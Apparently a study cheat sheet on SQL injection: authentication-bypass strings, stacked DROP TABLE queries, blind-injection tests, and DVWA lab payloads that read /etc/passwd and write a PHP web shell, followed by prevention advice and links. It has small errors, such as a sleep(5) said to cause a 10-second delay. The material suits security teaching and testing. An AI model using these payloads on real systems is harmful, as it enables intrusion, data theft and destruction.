Any web application that has a SQL database can be vulnerable to SQL injection attacks, if the user input isn't validated.
Via client input, the attacker can injects a SQL statement and access the application's database. 
This attack is more attach in older applications .  
This attack is more attach in older applications that use PHP or ASP.

# Impacts

* Read sensitive data (spoof identities, for example)
* Modify information (Insert/Update/Delete)
* Perform administration operations
* In some cases, execute commands in the OS

# Examples
For Windows computers:
```
"or 1=1--"
' or 1=1--'
```

For Linux machines:
```
'or 1 --'
"or 1 --"
```
```
txtUserId = getRequestString("UserId");
txtSQL = "SELECT * FROM Users WHERE UserId = " + txtUserId;
```
__________________________________________________________________
UserId: 105 OR 1=1

**OR 1=1 is always TRUE**

The SQL statement will look like this:

```
SELECT * FROM Users WHERE UserId = 105 OR 1=1;
```
__________________________________________________________________
```
User Name: " or ""="
```
***OR ""="" is always TRUE***

The code at the server will create a valid SQL statement like this:

```
SELECT * FROM Users WHERE Name ="" or ""=""
```
__________________________________________________________________
```
User id: 105; DROP TABLE Suppliers
```

The SQL statement would look like this:

```
SELECT * FROM Users WHERE UserId = 105; DROP TABLE Suppliers;
```
__________________________________________________________________

Commenting the rest of the query might be useful

Username: admin'--
__________________________________________________________________

Both of them work by getting rid of stuff at the end of the query

ID: 10; DROP TABLE members /* 

ID:  10; DROP TABLE members --

__________________________________________________________________

If Statements are very important for  Blind SQL Injection:

```
if ((select user) = 'sa' OR (select user) = 'dbo') select 1 else select 1/0 (S) 
```

ps: This will divide by zero  if logged user is not "sa" or "dbo".

_________________________________________________________________________

# DVWA examples

**LFI via SQL injection**

```
1' or 1 UNION SELECT user, LOAD_FILE('/etc/passwd') from users #
```
_________________________________________________________________________

**File Upload via SQL Injecion**

```
' union select user, 'testing file upload' into outfile '/var/www/html/DVWA-master/new_file.php' from users#
outfile '/var/www/html/DVWA-master/new_file.php' from users#
```
___________________________________________________________________________

**RCE via SQL Injection**

```
 ' union select user, '<?php echo shell_exec($_GET[''cmd'']); ?>' into outfile '/var/www/html/DVWA-master/shell.php' from users#
```



 
# QUESTIONS


**What queries/input do you use to figure out if there might be a SQL injection vuln?**

A: We can start injecting ' or ", also inserting an always-true condition such as ```1' or '1' = '1``` can work as well


**How do you know their might be a SQL vuln?**

Error message like ‘Internal Server Error‘ as a search result, or if a blank page loaded, or the page does not react to the input, or if malicious code is executed it shows the app can be susceptible to sQLi.


**For "blind sql injection" they don't display error messages. How can you determine if there might be SQLi vuln?**

There are two ways an attacker can test for blind SQL injection:  Content-based Blind SQL Injection and Time-based Blind SQL Injection
* **Content-based Blind SQL Injection:**

Here, the attacker will compare the TRUE or FALSE results of different queries.

Example:
```
www.example.com/test.php?id=4234
```
If the attacker craft this URL to contain a FALSE statement, it will look like this:
```
www.example.com/test.php?id=4234 and 1=3
```
To make sure that there is a SQL injection vulnerability, the attacker now makes a TRUE statement in the URL, such as:

```
www.example.com/test.php?id=4234 and 1=1
```

If the website proceeds normally, it means it is vulnerable to Blind SQL injection.

 
* **Time Based Blind SQL Injection**:  use ```sleep``` to pause database for a specific amount of time

Example:

```
http://www.example.com/item.php?id=34 and if(1=1, sleep(5), false)
```

This will delay the app for 10 seconds.


**What can you do with a SQL injection? hint: what does attacker want to achieve as end-goal?**

```
# uploading webshell
SELECT "<?php exec($_GET['cmd']) ?>" INTO OUTFILE "/path/to/webshell.php"
```
* Steps

1. Identify the vulnerability.
2. Fingerprint server.
3. Enumerate data from the database.
4. Upload a backdoor.

**What are the best way to prevent agains SQLi?**
* Use of Prepared Statements (with Parameterized Queries)
* Use of Stored Procedures
* White List Input Validation
* Escaping All User Supplied Input
Secondary defenses:
* Enforcing Least Privilege
* Performing White List Input Validation as a Secondary Defense

# PHP SQLi sinks
* Sinks: 
* sql_query, mysqli_query, query, prepare, execute, mysql_query
* pg_query
* pg_shadow
* odbc_exec
* mssql_query
* difference between mysql, mssql and postgres


# Resources

* https://www.veracode.com/security/sql-injection
* https://www.owasp.org/index.php/SQL_Injection
* https://www.w3schools.com/sql/sql_injection.asp
* https://www.acunetix.com/websitesecurity/sql-injection/
* https://www.guru99.com/learn-sql-injection-with-practical-example.html
* http://sqlfiddle.com
* https://security.stackexchange.com/questions/77039/can-sql-injection-lead-to-remote-code-execution
* http://www.introtobackdoors.com/defcon23hackingsqlionlamp.pdf
* https://www.youtube.com/watch?v=clczL7x1T4Y 
* https://github.com/OWASP/CheatSheetSeries/blob/master/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.md
* https://www.netsparker.com/blog/web-security/sql-injection-cheat-sheet/
* http://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet
